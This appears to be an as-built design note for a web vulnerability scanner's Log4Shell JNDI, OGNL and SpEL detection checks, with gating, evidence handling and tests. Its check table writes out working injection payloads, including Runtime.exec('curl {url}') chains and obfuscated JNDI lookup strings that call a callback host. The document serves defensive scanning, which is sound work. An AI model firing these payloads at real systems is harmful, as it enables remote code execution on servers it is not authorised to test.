# JNDI / OGNL / SpEL Gadget Chains — As-Built (Phase 4i)

Phase 4i moves expression-injection detection beyond arithmetic evaluation
proof. The A2 `ssti.expression` / `el.expression` checks show that an engine
evaluates expressions; the A3 checks here inject Java object-graph gadgets that
resolve an attacker-controlled hostname or make an HTTP request. A callback to
the OAST listener proves the evaluator reached Java classes
(`Runtime`, `InetAddress`, `URL`, JNDI) — exploitation, not just reflection or
arithmetic.

All probes reuse the existing blind-check machinery
(`crates/vane-checks/src/blind_checks.rs`): Request scope, one minted payload
per insertion point, probes through `AuditHttp`, and correlation via
`wait_any` plus late callbacks. They are inert when OAST is disabled and are
gated behind `Phase::A3` (medium tier and above).

## 1. Checks

| Check | `id()` | Issue def | Phase | Sink | Templates / proof |
|---|---|---|---|---|---|
| Log4Shell-style JNDI | `log4shell.jndi` | `3146240` | A3 | `User-Agent`, `Referer`, `X-Forwarded-For` headers plus all non-header/non-body/non-path params | 7 lookup expressions: `ldap`, `ldaps`, `rmi`, `dns`, `${lower:j}`, `${lower:l}${lower:d}ap`, and `${env:VANE:-j}ndi`; any DNS resolution of the minted domain confirms evaluation |
| OGNL gadget chain | `ognl.gadget` | `1052448` | A3 | all points except `entire_body` and `url_path_filename` (including headers) | 4 templates: `%{@java.net.InetAddress@getByName('{domain}')}`, `%{@java.lang.Runtime@getRuntime().exec('curl {url}')}`, `%{(#rt=@java.lang.Runtime@getRuntime()).(#rt.exec('curl {url}'))}`, `${@java.net.InetAddress@getByName('{domain}')}`; DNS or HTTP callback confirms OGNL evaluation |
| SpEL gadget chain | `spel.gadget` | `1052448` | A3 | same insertion-point filter | 5 templates: `${T(java.net.InetAddress).getByName('{domain}')}`, `${T(java.lang.Runtime).getRuntime().exec('curl {url}')}`, `#{T(java.net.InetAddress).getByName('{domain}')}`, `[[${T(java.lang.Runtime).getRuntime().exec('curl {url}')}]]`, `${new java.net.URL('{url}').openConnection().getInputStream()}`; DNS or HTTP callback confirms SpEL evaluation |

Both OGNL and SpEL checks reuse issue definition `1052448` ("Expression
language injection") from `issue-defs/active.toml`: they are expressions of the
same vulnerability class, and the finding detail names the evaluated family
(OGNL/SpEL). If the A2 arithmetic check already reported the same parameter,
consolidation merges evidence and OAST interactions into one finding.

`{url}` and `{domain}` are filled from the single `OastPayload` minted for the
insertion point (`payload.url` = HTTP callback URL, `payload.domain` =
`<id>.<zone>`). JSON insertion points are re-quoted/escaped through
`encode_splice`; other kinds splice raw bytes and the HTTP stack routes by the
spliced target line. The Log4Shell check chooses candidate parameter points
plus the three log-like headers; it skips `entire_body` and path points. The
OGNL/SpEL checks probe every parameter/header point except `entire_body` and
`url_path_filename` (a code fragment cannot be a path segment).

## 2. Detection and evidence

For each insertion point the check mints one payload bound to its issue
definition, URL, and parameter, then sends every template with that same
payload. Any callback produces a `Certain` finding:

- detail: `Parameter '<name>' triggered an out-of-band callback (...). <family>`
- `parameter`: the insertion-point name
- `evidence`: base exchange plus every probe exchange that was sent
- `oast`: interaction rows (`protocol`, `remote`, `detail`, timestamp)

Callbacks for a payload that arrive after the check's wait window still become
findings through the runner's late-correlation path. Because one payload is
shared across all templates for a parameter, a single interaction proves that
at least one template was evaluated; the probe request bytes in evidence show
which syntaxes were attempted.

## 3. Configuration and gating

- `Phase::A3` is enabled by `medium_active` or `intrusive_active`; light scans
  (A1/A2) never send these probes.
- Every check reports `uses_oast() == true`, so the runner starts the OAST
  listener only when one of these checks is selected and `[oast] enabled`.
  With OAST unavailable (`ctx.oast == None`) the checks return no findings and
  send nothing.
- Default loopback OAST URLs target the local fixture; for remote targets set
  `[oast] advertised_host` so payload URLs use `http://<id>.<zone>:<port>/`.
- No config/preset schema changes were required — `medium`/`intrusive` already
  enable A3 and OAST.

## 4. CLI, demo, and verification

```sh
vane scan $TARGET --preset examples/gadget-demo/preset.toml --out /tmp/gadgets
```

`examples/gadget-demo/` runs a Python target with `/ognl`, `/spel`, and `/log`
sinks and fixed OAST loopback ports; the scan reports three out-of-band
confirmations: Expression language injection on `/ognl` and `/spel` (issue
`1052448`, parameter `expr`) and External service interaction (DNS) on `/log`
(issue `3146240`, parameter `msg`). A light-tier scan reports none of them.

- `vane-checks` unit tests: gadget table completeness (ids, A3, Request scope,
  OAST flag, issue `1052448`, every template carries a callback placeholder,
  OGNL `%{}` and SpEL `T(java.` forms) and JNDI template scheme/obfuscation
  coverage (all templates carry the minted domain).
- `crates/vane-audit/tests/e2e_gadgets.rs`: live fixture endpoints emulate
  OGNL/SpEL/JNDI evaluation and make real DNS/HTTP callbacks against the shared
  `OastServer`; one finding per endpoint with OAST evidence, no cross-family
  callbacks on an inert `/safe` control, and a second test proving light tier
  sends no A3 gadget/JNDI probes.
- `docs/06-oast.md` lists the expanded blind-check corpus and
  `examples/gadget-demo/` is the live demo.

## 5. Limits (roadmap)

- The listener provides DNS + HTTP callbacks; JNDI templates resolve the host
  via DNS as proof, without hosting LDAP/RMI servers or delivering serialized
  gadget payloads. Class-loading exploitation depth beyond lookup resolution is
  out of scope.
- OGNL/SpEL templates target common Java object-graph forms; engine-specific
  sandbox-escape chains (for example full Struts2 member-access bypasses) are
  intentionally not bundled in the default corpus.
- No SSTI OAST gadget templates yet (arithmetic `ssti.expression` remains the
  A2 proof for template engines).
- HTTP smuggling/desync (A5) shipped in Phase 4j; see
  [`15-smuggling.md`](15-smuggling.md).
